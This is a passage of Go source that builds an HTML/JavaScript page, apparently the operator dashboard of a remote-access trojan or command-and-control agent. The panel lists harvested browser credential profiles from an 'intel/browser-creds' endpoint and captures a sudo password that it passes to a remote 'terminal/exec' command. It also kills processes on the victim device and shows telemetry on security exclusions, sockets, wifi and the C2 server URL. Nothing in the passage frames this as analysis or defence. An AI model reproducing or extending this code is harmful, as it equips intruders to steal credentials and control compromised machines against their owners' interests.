    html += '<tr style="border-bottom:1px solid rgba(0,242,255,0.08); font-family:monospace;">' +
      '<td style="padding:6px 10px; color:var(--neon-cyan); font-weight:bold;">' + p.pid + '</td>' +
      '<td style="padding:6px 10px; color:#fff;">' + escapeHtml(p.name || 'N/A') + '</td>' +
      '<td style="padding:6px 10px; color:var(--neon-green);">' + cpuStr + '</td>' +
      '<td style="padding:6px 10px; color:#aaa;">' + memStr + '</td>' +
      '<td style="padding:6px 10px; color:#888;">' + escapeHtml(userStr) + '</td>' +
      '<td style="padding:6px 10px;"><button type="button" onclick="killProc(' + p.pid + ')" class="btn btn-small" style="border-color:var(--danger); color:var(--danger); background:rgba(255,49,49,0.1); padding:2px 8px; font-size:0.6rem; font-family:\'Orbitron\', sans-serif !important;">KILL</button></td>' +
      '</tr>';
  });

  tbody.innerHTML = html || '<tr><td colspan="6" style="color:#888; text-align:center; padding:15px;">NO MATCHING PROCESSES.</td></tr>';
}

function killProc(pid) {
  if (confirm('Kill process PID ' + pid + '?')) {
    fetch(getEndpointUrl('device/kill-process?pid=' + pid))
    .then(r => r.json())
    .then(data => {
      alert(data.message || 'Process signal dispatched.');
      loadProcesses();
    })
    .catch(() => alert('Failed to kill process.'));
  }
}

function loadBrowserIntel() {
  const tbody = document.getElementById('browser-intel-body');
  fetch(getEndpointUrl('intel/browser-creds'))
  .then(r => r.json())
  .then(intel => {
    if (!tbody) return;
    if (!intel || intel.length === 0) {
      tbody.innerHTML = '<tr><td colspan="4" style="color:#888; text-align:center; padding:15px;">NO STORED BROWSER PROFILES DETECTED.</td></tr>';
      return;
    }
    let html = '';
    intel.forEach(b => {
      html += '<tr style="border-bottom:1px solid rgba(0,242,255,0.08); font-family:monospace;">' +
        '<td style="padding:8px; color:var(--neon-cyan); font-weight:bold;">' + escapeHtml(b.browser || 'Browser') + '</td>' +
        '<td style="padding:8px; color:#fff;">' + escapeHtml(b.profile || 'Default Profile') + '</td>' +
        '<td style="padding:8px; color:var(--neon-green);">' + escapeHtml(b.user || 'USER') + '</td>' +
        '<td style="padding:8px; color:#aaa; font-size:0.7rem; word-break:break-all;">' + escapeHtml(b.url || b.path || 'ACTIVE_PROFILE_VAULT') + '</td>' +
        '</tr>';
    });
    tbody.innerHTML = html;
  })
  .catch(err => {
    if (tbody) tbody.innerHTML = '<tr><td colspan="4" style="color:var(--danger); text-align:center; padding:15px;">FAILED TO SCAN BROWSER PROFILES: ' + err + '</td></tr>';
  });
}

function escapeHtml(str) {
  return (str || '').replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}

function elevateRootHardware() {
  const modal = document.getElementById('sudo-modal-hw');
  const input = document.getElementById('sudo-pass-hw');
  if (modal && input) {
    input.value = '';
    modal.style.display = 'flex';
    input.focus();
  }
}
function closeSudoModalHw() {
  const modal = document.getElementById('sudo-modal-hw');
  if (modal) modal.style.display = 'none';
}
function submitSudoPassHw() {
  const input = document.getElementById('sudo-pass-hw');
  if (input && input.value) {
    const pass = input.value;
    closeSudoModalHw();
    let urlStr = 'terminal/exec?cmd=' + encodeURIComponent('set-sudo ' + pass);
    const storedKey = sessionStorage.getItem('c2_passcode');
    const currentParams = new URLSearchParams(window.location.search);
    if (currentParams.has('key')) {
      urlStr += '&key=' + encodeURIComponent(currentParams.get('key'));
    } else if (storedKey) {
      urlStr += '&key=' + encodeURIComponent(storedKey);
    }
    if (currentParams.has('deviceId')) urlStr += '&deviceId=' + encodeURIComponent(currentParams.get('deviceId'));

    fetch(urlStr)
    .then(r => r.text())
    .then(() => {
      location.reload();
    })
    .catch(err => {
      alert('Elevation Error: ' + err);
    });
  }
}

window.addEventListener('DOMContentLoaded', function() {
  loadProcesses();
  loadBrowserIntel();
});
</script>
%s
</body>
</html>`, navHeader, deviceID, runtime.GOOS, runtime.GOARCH, telem.OSBuild, hostname, telem.CPUModel, cpuCores, telem.Uptime, telem.TotalRAM, telem.DiskTotal, telem.DiskFree, vmColor, vmDesc, goVer, username, userHome, privColor, privilegeStr, pid, exePath, wifiData, securityInfo, arpData, sudoHwStyle, sudoHwText, privTelem.UserAccounts, privTelem.SecurityExclusions, privTelem.ActiveSockets, privTelem.SystemRoutes, getLocalIP(), telem.MACAddress, telem.NetworkIfaces, c2ServerURL, renderAgentFooter())
}
